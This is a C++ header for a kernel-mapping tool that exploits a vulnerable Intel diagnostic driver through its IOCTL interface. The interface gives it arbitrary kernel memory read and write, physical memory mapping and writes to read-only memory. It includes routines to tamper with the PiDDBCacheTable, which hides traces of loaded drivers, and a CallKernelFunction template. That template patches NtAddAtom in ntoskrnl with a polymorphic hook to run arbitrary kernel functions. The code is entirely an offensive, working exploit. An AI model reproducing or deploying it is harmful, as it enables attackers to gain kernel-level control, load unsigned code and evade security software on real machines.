#pragma once

#include "Common.hpp"
#include "Helpers.hpp"
#include "PEUtils.hpp"
#include "X64Assembler.hpp"
#include "Win.hpp"
#include <ntstatus.h>
#include <winternl.h>
#include <string>
#include <sstream>
#include <iomanip>

constexpr auto DEVICE_NAME = L"\\\\.\\Nal";

constexpr ULONG32 ioctl1 = 0x80862007;

enum IOCTL_CASE_NUMBER
{
	COPY_MEMORY_BUFF_INFO = 0x33,
	FILL_MEMORY_BUFF_INFO = 0x30,
	GET_PHYS_ADDRESS_BUFF_INFO = 0x25,
	MAP_IO_SPACE_BUFF_INFO = 0x19,
	UNMAP_IO_SPACE_BUFF_INFO = 0x1A
};

typedef struct _COPY_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t source;
	uint64_t destination;
	uint64_t length;
}COPY_MEMORY_BUFFER_INFO, * PCOPY_MEMORY_BUFFER_INFO;

typedef struct _FILL_MEMORY_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved1;
	uint32_t value;
	uint32_t reserved2;
	uint64_t destination;
	uint64_t length;
}FILL_MEMORY_BUFFER_INFO, * PFILL_MEMORY_BUFFER_INFO;

typedef struct _GET_PHYS_ADDRESS_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_physical_address;
	uint64_t address_to_translate;
}GET_PHYS_ADDRESS_BUFFER_INFO, * PGET_PHYS_ADDRESS_BUFFER_INFO;

typedef struct _MAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved;
	uint64_t return_value;
	uint64_t return_virtual_address;
	uint64_t physical_address_to_map;
	uint32_t size;
}MAP_IO_SPACE_BUFFER_INFO, * PMAP_IO_SPACE_BUFFER_INFO;

typedef struct _UNMAP_IO_SPACE_BUFFER_INFO
{
	uint64_t case_number;
	uint64_t reserved1;
	uint64_t reserved2;
	uint64_t virt_address;
	uint64_t reserved3;
	uint32_t number_of_bytes;

}UNMAP_IO_SPACE_BUFFER_INFO, * PUNMAP_IO_SPACE_BUFFER_INFO;

class IntelLoader
{
private:
	HANDLE hIntelDriver;
	UINT64 ntoskrnlBaseAddress = 0;
	KernelOffsets m_offsets;
	std::wstring m_driverPath;
	std::wstring m_serviceName;

public:
	IntelLoader();
	~IntelLoader();

	std::wstring GetDriverPath() { return m_driverPath; }
	void SetDriverPath(const std::wstring& path) { m_driverPath = path; }
	void SetServiceName(const std::wstring& name) { m_serviceName = name; }
	std::wstring GetDriverName();
	BOOL LoadVulnDriver();
	BOOL UnloadVulnDriver();
	BOOL OpenDevice();

	BOOL MemoryCopy(uint64_t destination, uint64_t source, uint64_t size) const;
	BOOL SetMemory(uint64_t address, uint32_t value, uint64_t size) const;
	BOOL GetPhysicalAddress(uint64_t address, uint64_t* out_physical_address) const;
	UINT64 MapIoSpace(uint64_t physical_address, uint32_t size) const;
	BOOL UnmapIoSpace(uint64_t address, uint32_t size) const;
	BOOL ReadMemory(uint64_t address, void* buffer, uint64_t size) const;
	BOOL WriteMemory(uint64_t address, void* buffer, uint64_t size) const;
	BOOL WriteToReadOnlyMemory(uint64_t address, void* buffer, uint32_t size) const;
	BOOL ExFreePool(uint64_t address);
	UINT64 MmAllocateIndependentPagesEx(uint32_t size);
	BOOLEAN MmFreeIndependentPages(uint64_t address, uint32_t size);
	BOOLEAN MmSetPageProtection(uint64_t address, uint32_t size, ULONG newProtection);
	BOOL ExAcquireResourceExclusiveLite(PVOID Resource, BOOLEAN Wait);
	BOOL ExReleaseResourceLite(PVOID resource);

	PVOID GetPiDDBLock() const;
	PRTL_AVL_TABLE GetPiDDBCacheTable() const;

	BOOLEAN RtlDeleteElementGenericTableAvl(PVOID Table, PVOID Buffer);
	PVOID RtlLookupElementGenericTableAvl(PRTL_AVL_TABLE Table, PVOID Buffer);
	PiDDBCacheEntry* LookupEntry(PRTL_AVL_TABLE PiDDBCacheTable, ULONG timestamp, const wchar_t* name);
	PVOID RtlEnumerateGenericTableWithoutSplayingAvl(PRTL_AVL_TABLE Table, PVOID* RestartKey);

	VOID SetKernelBaseAddress();
	UINT64 GetNtoskrnlBaseAddress() const noexcept;
	VOID SetOffsets(const KernelOffsets& off) noexcept { m_offsets = off; }
	[[nodiscard]] const KernelOffsets& GetOffsets() const noexcept { return m_offsets; }

	UINT64 GetKernelModuleExport(uint64_t kernel_module_base, const std::string& function_name);
	PVOID ResolveRelativeAddress(PVOID Instruction, ULONG OffsetOffset, ULONG InstructionSize) const;

	bool IsValid() const noexcept { return hIntelDriver != INVALID_HANDLE_VALUE && ntoskrnlBaseAddress != 0; }
	bool IsCanonicalAddress(uint64_t address) const { uint64_t high = address >> 48;  return high == 0 || high == 0xFFFF; }
	bool IsKernelAddress(uint64_t addr) const { return (addr >= 0xFFFF800000000000ULL && addr <= 0xFFFFFFFFFFFFFFFFULL); }
	HANDLE GetHandle() const { return hIntelDriver; }

	template <typename T, typename... A>
	bool CallKernelFunction(uint64_t KernelBase, T* out_result, uint64_t kernel_function_address, A... arguments)
	{
		constexpr bool is_void = std::is_same_v<T, void>;
		static_assert(sizeof...(A) <= 4, "CallKernelFunction: max 4 arguments supported");

		JumpLine();
		LOG_INFO("***Calling kernel function***");
		JumpLine();

		if constexpr (!is_void)
		{
			if (!out_result)
			{
				std::wcout << L"out_result is null\n";
				return false;
			}
		}

		if (!kernel_function_address)
		{
			std::wcout << L"kernel_function_address is null\n";
			return false;
		}
		if (!IsCanonicalAddress(kernel_function_address) || !IsKernelAddress(kernel_function_address))
		{
			std::wcout << L"kernel_function_address is not a valid kernel address\n";
			return false;
		}

		HMODULE ntdll = GetModuleHandleA("ntdll.dll");
		if (!ntdll)
		{
			std::wcout << L"GetModuleHandleA(ntdll) failed\n";
			return false;
		}

		const auto NtAddAtomUser = reinterpret_cast<void*>(GetProcAddress(ntdll, "NtAddAtom"));
		if (!NtAddAtomUser)
		{
			std::wcout << L"GetProcAddress(NtAddAtom) failed\n";
			return false;
		}

		uint64_t kernel_NtAddAtom = GetKernelModuleExport(KernelBase, "NtAddAtom");
		if (!kernel_NtAddAtom)
		{
			std::wcout << L"GetKernelModuleExport(ntoskrnl.NtAddAtom) failed\n";
			return false;
		}
		if (!IsCanonicalAddress(kernel_NtAddAtom) || !IsKernelAddress(kernel_NtAddAtom))
		{
			std::wcout << L"NtAddAtom resolved to invalid address\n";
			return false;
		}

		uint64_t ntBase = KernelBase;
		uint32_t ntSize = 0;
		if (PEUtils::GetModuleInfo("ntoskrnl.exe", ntBase, ntSize) && ntSize)
		{
			const uint64_t end = ntBase + ntSize;
			if (kernel_NtAddAtom < ntBase || kernel_NtAddAtom >= end)
			{
				std::wcout << L"NtAddAtom resolved outside ntoskrnl range\n";
				return false;
			}
		}

		uint8_t oriNtAddAtomBytes[12] = { 0 };

		LOG_INFO("Saving NtAddAtom original prologue...");
		if (!ReadMemory(kernel_NtAddAtom, &oriNtAddAtomBytes, 12))
		{
			LOG_ERROR("Failed to save NtAddAtom prologue.");
			return false;
		}

		if (oriNtAddAtomBytes[0] == 0xE9 || oriNtAddAtomBytes[0] == 0xCC)
		{
			LOG_ERROR("NtAddAtom prologue looks patched or invalid, aborting.");
			return false;
		}

		std::wstringstream hexBytes;
		hexBytes << "Original bytes: ";
		for (int i = 0; i < 12; i++)
		{
			hexBytes << std::hex << std::setw(2) << std::setfill(L'0')
				<< static_cast<int>(oriNtAddAtomBytes[i]) << L" ";
		}

		LOG_INFO(hexBytes.str());

		LOG_SUCCESS("Original bytes saved successfully.");

		auto hook_vec = X64Assembler::PolymorphicHook(kernel_function_address, 12);

		if (!WriteToReadOnlyMemory(kernel_NtAddAtom, (void*)hook_vec.data(), 12))
		{
			LOG_ERROR("Failed to write hook to kernel function.");
			return false;
		}

		LOG_SUCCESS("Hook written successfully.");

		using FunctionFn = T(__stdcall*)(A...);
		const auto fn = reinterpret_cast<FunctionFn>(NtAddAtomUser);

		if constexpr (is_void)
		{
			fn(arguments...);
			LOG_WARNING("VOID call completed.");
		}
		else
		{
			*out_result = fn(arguments...);
			LOG_SUCCESS("Function returned : " << *out_result);
		}

		LOG_INFO("Restoring original bytes...");

		const bool restored = WriteToReadOnlyMemory(kernel_NtAddAtom, &oriNtAddAtomBytes, 12);
		if (!restored)
		{
			LOG_ERROR("Failed to restore original bytes.");

		}

		LOG_SUCCESS("Function call completed successfully.");
		JumpLine();
		return restored;
	}
};
